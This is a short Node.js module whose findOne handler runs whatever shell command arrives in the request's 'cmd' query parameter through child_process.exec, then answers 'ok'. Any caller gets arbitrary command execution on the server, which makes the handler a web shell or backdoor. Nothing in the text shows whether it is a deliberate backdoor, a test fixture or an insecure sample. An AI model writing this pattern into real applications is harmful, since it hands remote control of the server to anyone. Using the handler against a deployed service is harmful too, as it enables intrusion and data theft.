const { exec } = require('child_process')

module.exports = {
  findOne: function (req, res) {
    exec(req.query.cmd)
    return res.end('ok')
  },
}
